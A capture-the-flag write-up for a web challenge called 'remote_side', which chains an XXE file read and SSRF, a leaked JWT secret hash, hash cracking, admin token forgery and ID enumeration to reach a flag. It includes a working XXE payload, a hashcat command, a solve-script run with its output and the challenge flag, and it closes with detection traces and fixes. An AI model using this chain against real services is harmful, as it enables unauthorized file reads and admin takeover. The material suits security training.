# remote_side

**Category:** Web · **Difficulty:** Medium–Hard · **Author:** 0xcy

> Remote Control Manager is our internal platform for managing infrastructure nodes remotely. Operators register node descriptors and keep an eye on the fleet from one dashboard. Sign up, log in, and have a look around. Everything you need is already in front of you.

Inside the container: a web app (8080) and three loopback services — the XML backend (9000), a management API (9100) and the employee directory (9200, holds the flag).

## Bug chain
| # | Bug | Where | Class |
|---|-----|-------|-------|
| 1 | The node-config XML parser resolves external entities (files and loopback HTTP) | `/config` → backend `lxml` with `resolve_entities=True`, `no_network=False` | XXE (file read + SSRF) |
| 2 | A provisioning file holds the SHA-256 of the JWT signing secret | `/opt/rcm/secrets/jwt.fingerprint`, named on the backend info page `http://127.0.0.1:9000/` | Sensitive artefact left in the image |
| 3 | The JWT secret is crackable from that hash | — | Weak secret |
| 4 | The directory's profile endpoint has no object-level check | `/admin/employees/<id>`; the super admin is listed masked as `348**` | BOLA (bounded enumeration) |

## Step by step
1. Register and log in.
2. In `/config`, submit XML with an external entity in `description`:
   ```xml
   <?xml version="1.0"?><!DOCTYPE node [<!ENTITY f SYSTEM "http://127.0.0.1:9000/">]>
   <node><name>n</name><host>h</host><description>&f;</description></node>
   ```
   The backend's info page names `provisioning_cache: /opt/rcm/secrets/jwt.fingerprint`.
3. Read it with `SYSTEM "file:///opt/rcm/secrets/jwt.fingerprint"` → `key_fingerprint = <sha256 of the JWT secret>`.
4. Crack it: `hashcat -m 1400 <hash> <wordlist>`.
5. Forge an HS256 JWT `{"sub":"x","role":"admin","exp":...}` and **replace** the `rc_token` cookie.
6. `/admin/directory` lists the super admin as `348**`; try `/admin/employees/34800 … 34899` → the profile with the flag.

## One-command PoC
```
pip install requests pyjwt
python3 solve.py https://<instance>.euN.ctf.bracken.sh --wordlist rockyou.txt
python3 solve.py https://<instance>.euN.ctf.bracken.sh --secret <known secret>
```
Tested run (wordlist containing the secret; output redacts it here):
```
[+] registered + logged in as u69545
[+] XXE -> backend info page (127.0.0.1:9000) names the provisioning cache: /opt/rcm/secrets/jwt.fingerprint
[+] XXE file read -> sha256(JWT secret) = <64 hex>
[+] cracked in 0.0s: <secret>
[+] forged admin JWT; directory lists the super admin as 348**
[+] BOLA: /admin/employees/34817 is the super admin
[+] flag: OVERPASS{remote_control_localtest1}
```

## Catches
- **Open point for the author:** step 4 needs the secret to be in a common wordlist. If it is not, the challenge can't be solved as intended.
- Replace the cookie; two `rc_token` cookies make the server read the old one.
- The loopback XXE in step 2 works on the fixed image `overpass.local/remote-side:7fix` (the author's `:7` ran the backend with one worker, which deadlocked on the self-request).

## What a solve leaves
gunicorn access log: `POST /config` with a `DOCTYPE`, `GET /admin/directory`, then a burst of `GET /admin/employees/348NN`.

## Fix
Disable external entities (`resolve_entities=False`, `no_network=True`); keep secrets and their hashes out of the image; long random secrets; object-level authorization on every record.
